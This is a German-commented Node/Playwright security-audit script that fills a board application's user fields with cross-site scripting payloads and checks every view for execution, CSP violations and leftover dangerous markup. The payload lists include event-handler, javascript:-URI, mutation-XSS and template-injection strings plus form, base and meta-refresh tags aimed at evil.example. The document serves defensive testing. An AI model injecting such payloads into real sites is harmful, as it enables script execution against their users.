// XSS in der Oberfläche: Angriffstexte in jedes Feld, das Personen befüllen können, dann jede Ansicht im Browser öffnen.
// Aufruf: node dev/audit/xss.mjs  (Dev-Stack läuft; legt eigene Personen xa/xe und ein Projekt „XSS …“ an, löscht nichts). Nutzt Playwright aus dev/e2e.
// Erkennung je Ansicht: (1) ausgeführt – window.__xss wurde aufgerufen (Ereignis-Handler, javascript:, srcdoc); (2) CSP-Verletzung (securitypolicyviolation);
// (3) überlebt – gefährliche Reste im DOM, auch wenn nichts lief (on…-Attribute, javascript:-Adressen, iframe/form/base/meta aus Inhalten, fremde Bilder).
// Drei Durchläufe: Desktop und Handy mit abgeschalteter CSP (bypassCSP: prüft die Säuberung selbst), Desktop mit echter CSP (zählt Verletzungen).
import { launch, login, BASE, api, quiet, until } from '../e2e/lib.mjs';
import { execSync } from 'node:child_process';
import { mkdtempSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';

// ---------- Angriffstexte ----------
const W = 'zielwort'; // taucht in jedem Text auf (Suche)
const short = t => `${W}<img src=x onerror=__xss('${t}')>`; // für kurze Felder (Labels 50 Zeichen)
const mid = t => `${W}<img src=x onerror=__xss('${t}1')>"><svg onload=__xss('${t}2')>`; // Namen bis 100
const long = t => [W, `<img src=x onerror=__xss('${t}1')>`, `"><svg/onload=__xss('${t}2')>`, `<a href="javascript:__xss('${t}3')">j</a>`, `<iframe srcdoc="<script>parent.__xss('${t}4')</script>"></iframe>`,
  `<form action="https://evil.example/f"><input name=q></form>`, `[md](javascript:__xss('${t}5'))`, `{{constructor.constructor('__xss("${t}6")')()}}`].join(' ');
const html = t => [`<p>${W}</p>`, `<img src=x onerror=__xss('${t}1')>`, `<a href="javascript:__xss('${t}2')">j</a>`, `<a href=" JaVaScRiPt:__xss('${t}3')">k</a>`, `<a href="&#106;avascript:__xss('${t}4')">e</a>`,
  `<svg><a xlink:href="javascript:__xss('${t}5')"><text>s</text></a></svg>`, `<details open ontoggle=__xss('${t}6')>d</details>`, `<iframe srcdoc="<script>parent.__xss('${t}7')</script>"></iframe>`,
  `<math><mtext><table><mglyph><style><img src=x onerror=__xss('${t}8')>`, `<noscript><p title="</noscript><img src=x onerror=__xss('${t}9')>">`, `<a href="att:00000000-0000-0000-0000-000000000000" onmouseover=__xss('${t}10')>att</a>`,
  `<base href="https://evil.example/">`, `<meta http-equiv="refresh" content="0;url=https://evil.example">`, `<form action="https://evil.example/f"><button>Senden</button></form>`, `<p style="position:fixed;inset:0;background:red">überdeckt</p>`].join('\n');
const md = t => [`${W} **fett**`, `<img src=x onerror=__xss('${t}1')>`, `[a](javascript:__xss('${t}2'))`, `[b](JaVaScRiPt:__xss('${t}3'))`, `![c](x" onerror="__xss('${t}4'))`,
  `[d](https://evil.example "t\\" onmouseover=\\"__xss('${t}5')")`, `<javascript:__xss('${t}6')>`, `<details open ontoggle=__xss('${t}7')>x</details>`, `[e](&#106;avascript:__xss('${t}8'))`,
  `<noscript><p title="</noscript><img src=x onerror=__xss('${t}9')>">`, `[f](att:00000000-0000-0000-0000-000000000000 "x\\" onclick=\\"__xss('${t}10')")`, '```\n<img src=x onerror=__xss(\'' + t + '11\')>\n```', `@Xa <img src=x onerror=__xss('${t}12')>`].join('\n\n');

// ---------- Personen und Daten ----------
const b = await launch();
const A = await login(b, 'xa', {}, ['pinak-projektleiter'], { name: 'Xa' }); await A.ctx.storageState({ path: '/tmp/xss-xa.json' });
const E = await login(b, 'xe', {}, ['pinak-projektleiter'], { name: mid('UN') }); await E.ctx.storageState({ path: '/tmp/xss-xe.json' });
await A.ctx.close(); await E.ctx.close();
const a = await api('/tmp/xss-xa.json'), e = await api('/tmp/xss-xe.json');
const j = async r => { const x = await r; if (!x.ok()) throw new Error(`${x.url()} ${x.status()} ${(await x.text()).slice(0, 200)}`); return x.status() === 204 ? null : x.json(); };
const xa = await j(a.get('/api/me')), xe = await j(e.get('/api/me'));
const prj = await j(a.post('/api/projects', { data: { name: mid('PN') } }));
await j(a.patch('/api/projects/' + prj.id, { data: { timeTracking: true } }));
const board = await j(a.post('/api/boards', { data: { name: mid('BN'), projectId: prj.id } }));
const other = await j(a.post('/api/boards', { data: { name: mid('BO'), projectId: prj.id } }));
await j(a.post(`/api/boards/${board.id}/members`, { data: { email: 'xe@test.local', role: 'editor' } }));
let d = await j(a.get('/api/boards/' + board.id)); const [l1, l2, l3] = d.lists.map(x => x.id);
await j(a.patch('/api/lists/' + l1, { data: { name: mid('LN') } }));
await j(a.patch('/api/lists/' + l3, { data: { done: true } }));
const grp = await j(a.post(`/api/boards/${board.id}/label-groups`, { data: { name: short('LG') } }));
const lab = await j(a.post(`/api/boards/${board.id}/labels`, { data: { name: short('LB'), color: '#ef4444' } }));
await j(a.patch('/api/labels/' + lab.id, { data: { groupId: grp.id } })).catch(() => {});
const card = await j(e.post(`/api/lists/${l1}/cards`, { data: { title: long('CT') } }));
await j(e.patch('/api/cards/' + card.id, { data: { description: html('DE'), due: new Date(Date.now() + 86400e3).toISOString() } }));
await j(e.put(`/api/cards/${card.id}/labels/${lab.id}`)); await j(e.put(`/api/cards/${card.id}/members/${xa.id}`)); await j(e.put(`/api/cards/${card.id}/members/${xe.id}`));
await j(e.post(`/api/cards/${card.id}/checklists`, { data: { title: mid('KT') } }));
const chk = (await j(e.get('/api/cards/' + card.id))).checklists[0].id;
await j(e.post(`/api/checklists/${chk}/items`, { data: { text: long('KI') } }));
await j(e.post(`/api/cards/${card.id}/comments`, { data: { body: md('CM'), mentions: [xa.id] } }));
const png = Buffer.from('iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg==', 'base64');
const att = await j(e.post(`/api/cards/${card.id}/attachments`, { multipart: { file: { name: `${short('FN')}.png`, mimeType: 'image/png', buffer: png } } }));
await j(e.patch('/api/attachments/' + att.id, { data: { onCard: true } }));
await j(e.post(`/api/cards/${card.id}/attachments`, { multipart: { file: { name: `${short('FD')}.pdf`, mimeType: 'application/pdf', buffer: Buffer.from('%PDF-1.4') } } }));
await j(e.patch('/api/cards/' + card.id, { data: { title: long('CU') } })); // Verlauf: alter und neuer Titel
await j(a.post(`/api/cards/${card.id}/timer/start`)); await j(a.post(`/api/cards/${card.id}/timer/stop`));
const arch = await j(e.post(`/api/lists/${l2}/cards`, { data: { title: long('CA') } })); await j(e.post(`/api/cards/${arch.id}/archive`));
const del = await j(e.post(`/api/lists/${l2}/cards`, { data: { title: long('CD') } })); await j(e.delete('/api/cards/' + del.id));
const cv = await j(e.post(`/api/lists/${l2}/cards`, { data: { title: long('CV') } }));
await j(a.post('/api/keys', { data: { name: short('AK'), projectId: prj.id } }));
await j(a.post('/api/calendar-feeds', { data: { name: short('KF'), boardId: board.id } })).catch(x => console.log('Kalender-Abo:', x.message));
await j(a.post(`/api/projects/${prj.id}/services`, { data: { name: short('SV'), boards: [] } })).catch(x => console.log('Anbindung:', x.message));
console.log('Daten angelegt: Board', board.id, 'Karte', card.id);

// ---------- Erkennung ----------
const INIT = () => {
  window.__hits = []; window.__xss = t => window.__hits.push('ausgeführt ' + t);
  document.addEventListener('securitypolicyviolation', ev => window.__hits.push(`CSP ${ev.violatedDirective} ${String(ev.sample || ev.blockedURI || '').slice(0, 60)}`), true);
};
const SCAN = () => {
  const out = [];
  for (const el of document.querySelectorAll('*')) {
    if (el.closest('svg[aria-hidden], [data-lucide]')) continue;
    for (const at of el.attributes) {
      const n = at.name.toLowerCase(), v = at.value;
      if (n.startsWith('on')) out.push(`${el.tagName.toLowerCase()}[${n}]`);
      else if (['href', 'src', 'srcdoc', 'action', 'formaction', 'xlink:href', 'data'].includes(n) && (/^\s*(javascript|data:text|vbscript)/i.test(v) || v.includes('__xss') || (n !== 'href' && /evil\.example/.test(v)))) out.push(`${el.tagName.toLowerCase()}[${n}=${v.slice(0, 50)}]`);
    }
    const tag = el.tagName.toLowerCase();
    if (['iframe', 'base', 'object', 'embed'].includes(tag) || (tag === 'meta' && el.getAttribute('http-equiv') && !/^default-src 'none'/.test(el.getAttribute('content') || '')) || (tag === 'form' && /evil/.test(el.getAttribute('action') || '')) || (tag === 'img' && /\/x$|^x$/.test(el.getAttribute('src') || '')))
      out.push(`<${tag}> im DOM`);
    if (el.getAttribute('style')?.includes('position:fixed;inset:0')) out.push('style aus Inhalt (überdeckt)');
  }
  return out;
};

const results = []; // { pass, view, hits, dom }
const esc = async p => { for (let i = 0; i < 3; i++) await p.keyboard.press('Escape'); await quiet(p); };
async function check(p, pass, view) {
  await p.waitForTimeout(150); // Ereignis-Handler (onerror/onload) laufen nach dem Einfügen; dafür gibt es nichts Beobachtbares
  const hits = await p.evaluate(() => window.__hits.splice(0)).catch(() => ['(Seite weg)']);
  const dom = [...new Set(await p.evaluate(SCAN).catch(() => []))];
  results.push({ pass, view, hits, dom });
  console.log(`  ${hits.length || dom.length ? 'FUND' : 'ok  '} ${pass}: ${view}${hits.length ? ' | ' + hits.join(', ') : ''}${dom.length ? ' | DOM: ' + dom.join(', ') : ''}`);
}
const step = async (p, pass, view, fn) => { try { await fn(); await quiet(p); await check(p, pass, view); } catch (x) { console.log(`  ??   ${pass}: ${view} nicht erreicht (${String(x.message).split('\n')[0].slice(0, 120)})`); results.push({ pass, view, skipped: true }); } };
const allTabs = async (p, pass, dlg, name) => { const tabs = dlg.getByRole('tab'); const n = await tabs.count();
  for (let i = 0; i < n; i++) { const t = tabs.nth(i), label = (await t.innerText()).trim().slice(0, 30); await step(p, pass, `${name} › ${label}`, () => t.click()); } };

for (const [pass, opts] of [['Desktop ohne CSP', { viewport: { width: 1440, height: 900 }, bypassCSP: true }], ['Handy ohne CSP', { viewport: { width: 390, height: 844 }, isMobile: true, hasTouch: true, bypassCSP: true }],
  ['Desktop mit CSP', { viewport: { width: 1440, height: 900 } }]]) {
  console.log(`== ${pass}`);
  const ctx = await b.newContext({ storageState: '/tmp/xss-xa.json', reducedMotion: 'reduce', ...opts }); await ctx.addInitScript(INIT);
  const p = await ctx.newPage(); p.on('dialog', dg => { results.push({ pass, view: 'nativer Dialog', hits: ['dialog ' + dg.message()] }); dg.dismiss(); });
  await step(p, pass, 'Startseite', () => p.goto(BASE + '/'));
  // Gegenprobe: eine absichtlich eingefügte Lücke muss als Fund erscheinen (ohne CSP ausgeführt, mit CSP als Verletzung)
  await step(p, pass, 'Gegenprobe (muss FUND sein)', () => p.evaluate(() => document.body.insertAdjacentHTML('beforeend', '<img src=x onerror="__xss(\'KONTROLLE\')">')));
  await step(p, pass, 'Board', () => p.goto(`${BASE}/b/${board.id}`));
  await step(p, pass, 'Board › Beschreibung aufgeklappt', () => p.getByRole('button', { name: 'Beschreibung aufklappen' }).first().click());
  await step(p, pass, 'Filter', () => p.getByRole('button', { name: /^Filter/ }).first().click());
  await step(p, pass, 'Filter › Archiv', () => p.getByRole('dialog', { name: 'Filter' }).getByRole('button', { name: /^Archiv/ }).click());
  await esc(p);
  await step(p, pass, 'Kartendialog', () => p.goto(`${BASE}/b/${board.id}?karte=${card.id}`));
  const cd = p.getByRole('dialog').first();
  await allTabs(p, pass, cd, 'Kartendialog');
  await step(p, pass, 'Kartendialog › Bild groß', () => cd.getByRole('button', { name: /\.png/ }).first().click()); await p.keyboard.press('Escape');
  await step(p, pass, 'Karte kopieren', () => cd.getByRole('button', { name: /^Kopieren/ }).first().click());
  await esc(p);
  await step(p, pass, 'Archivierte Karte', () => p.goto(`${BASE}/b/${board.id}?karte=${arch.id}`)); await esc(p);
  await step(p, pass, 'Kalender', () => p.getByRole('button', { name: 'Kalender', exact: true }).first().click());
  await step(p, pass, 'Liste (wieder)', () => p.getByRole('button', { name: /^Listen?$|^Board$/ }).first().click()).catch(() => {});
  await p.goto(`${BASE}/b/${board.id}`); await quiet(p);
  await step(p, pass, 'Suche (dieses Board)', async () => { await p.keyboard.press('s'); await p.keyboard.type(W); await until(async () => (await p.getByRole('dialog').innerText()).includes(W) || true, 2000); await quiet(p); });
  await step(p, pass, 'Suche (alle Boards)', () => p.getByRole('button', { name: 'Alle Boards' }).click());
  await esc(p);
  await step(p, pass, 'Liste › Aktionen', () => p.getByRole('button', { name: /^Aktionen für Liste/ }).first().click());
  await step(p, pass, 'Liste löschen (Rückfrage)', () => p.getByRole('menuitem', { name: /Liste löschen/ }).click());
  await esc(p);
  await step(p, pass, 'Board verwalten', () => p.getByRole('button', { name: /Board verwalten|Ansicht anpassen/ }).first().click());
  await allTabs(p, pass, p.getByRole('dialog').first(), 'Board verwalten');
  await esc(p);
  await step(p, pass, 'Hauptmenü', () => p.getByRole('button', { name: /Hauptmenü/ }).first().click());
  await step(p, pass, 'Benachrichtigungen', () => p.getByRole('button', { name: /^Benachrichtigungen/ }).first().click());
  await esc(p);
  await step(p, pass, 'Mein Konto', async () => { await p.getByRole('button', { name: /Hauptmenü/ }).first().click().catch(() => {}); await p.getByRole('button', { name: /^Mein Konto/ }).first().click(); });
  await allTabs(p, pass, p.getByRole('dialog', { name: 'Mein Konto' }), 'Mein Konto');
  await esc(p);
  await step(p, pass, 'Projekte', async () => { await p.goto(BASE + '/'); await quiet(p); await p.getByRole('button', { name: 'Projekte' }).first().click(); });
  await step(p, pass, 'Projekt verwalten', () => p.getByRole('dialog').first().getByRole('button', { name: new RegExp(W) }).first().click());
  await allTabs(p, pass, p.getByRole('dialog').last(), 'Projekt verwalten');
  await esc(p);
  await step(p, pass, 'Zeiten', () => p.goto(BASE + '/zeiten'));
  await step(p, pass, 'Teilen', () => p.goto(BASE + '/teilen'));
  await ctx.close();
}

// ---------- Interaktion: Einfügen in den Editor, Bearbeiten, Toast, präparierte Adressen (als xe, Bearbeiter) ----------
{ const pass = 'Interaktion ohne CSP', ctx = await b.newContext({ storageState: '/tmp/xss-xe.json', reducedMotion: 'reduce', viewport: { width: 1440, height: 900 }, bypassCSP: true });
  await ctx.addInitScript(INIT); const p = await ctx.newPage(); p.on('dialog', dg => { results.push({ pass, view: 'nativer Dialog', hits: ['dialog ' + dg.message()] }); dg.dismiss(); });
  const paste = data => p.locator('.rte').first().evaluate((el, data) => { const dt = new DataTransfer(); for (const [k, v] of Object.entries(data)) dt.setData(k, v);
    el.dispatchEvent(new ClipboardEvent('paste', { clipboardData: dt, bubbles: true, cancelable: true })); }, data);
  await step(p, pass, 'Beschreibung im Bearbeiten', async () => { await p.goto(`${BASE}/b/${board.id}?karte=${card.id}`); await p.waitForSelector('.rte'); await p.locator('.rte').first().click(); });
  await esc(p);
  await step(p, pass, 'Einfügen HTML in den Editor', async () => { await p.goto(`${BASE}/b/${board.id}?karte=${cv.id}`); await p.waitForSelector('.rte'); await p.locator('.rte').first().click(); await paste({ 'text/html': html('PH'), 'text/plain': 'x' }); });
  await step(p, pass, 'Einfügen Markdown in den Editor', () => paste({ 'text/plain': md('PM') }));
  const openCv = async () => { await p.goto(`${BASE}/b/${board.id}?karte=${cv.id}`); await p.waitForSelector('.rte'); await quiet(p); };
  await step(p, pass, 'Eingefügtes gespeichert und neu geladen', async () => { await p.getByRole('dialog').first().getByRole('tab').first().click(); await quiet(p); await openCv(); });
  await step(p, pass, 'Kommentar über die Oberfläche', async () => { await openCv(); const ta = p.locator('textarea').first(); await ta.click(); await ta.fill(md('UI')); await p.getByRole('button', { name: 'Kommentieren' }).click(); await until(async () => (await p.getByText('fett').count()) > 1, 5000); });
  await step(p, pass, 'Archivieren (Toast mit Titel)', async () => { await openCv(); await p.getByRole('button', { name: 'Archivieren', exact: true }).first().click(); });
  for (const [n, u] of [['?karte= mit Angriff', `/b/${board.id}?karte=%3Cimg%20src%3Dx%20onerror%3D__xss('Q1')%3E`], ['/b/<Angriff>', `/b/%3Cimg%20src%3Dx%20onerror%3D__xss('Q2')%3E`],
    ['/zeiten?… mit Angriff', `/zeiten?von=%3Cimg%20src%3Dx%20onerror%3D__xss('Q3')%3E&person=javascript:__xss('Q4')`], ['#Angriff', `/#%3Cimg%20src%3Dx%20onerror%3D__xss('Q5')%3E`]
    ])
    await step(p, pass, 'Adresse ' + n, () => p.goto(BASE + u));
  await ctx.close(); }

// ---------- Export: uebersicht.html (wird außerhalb von Pinak geöffnet, ohne CSP) ----------
{ const r = await a.get(`/api/projects/${prj.id}/export?attachments=0&history=1`); const dir = mkdtempSync(join(tmpdir(), 'xss-')); writeFileSync(join(dir, 'x.zip'), await r.body());
  execSync(`cd ${dir} && unzip -o -q x.zip`); const ctx = await b.newContext(); await ctx.addInitScript(INIT); const p = await ctx.newPage();
  await p.goto('file://' + join(dir, 'uebersicht.html')); await check(p, 'Export', 'uebersicht.html (Datei, ohne CSP)'); await ctx.close(); }

await b.close();
const found = results.filter(r => (r.hits?.length || r.dom?.length) && !r.view.startsWith('Gegenprobe')), control = results.filter(r => r.view.startsWith('Gegenprobe') && (r.hits?.length || r.dom?.length)).length, skipped = results.filter(r => r.skipped);
console.log(`\n${results.length - skipped.length} Ansichten geprüft, ${found.length} mit Fund, ${skipped.length} nicht erreicht; Gegenprobe erkannt in ${control} von 3 Durchläufen`);
process.exit(0);
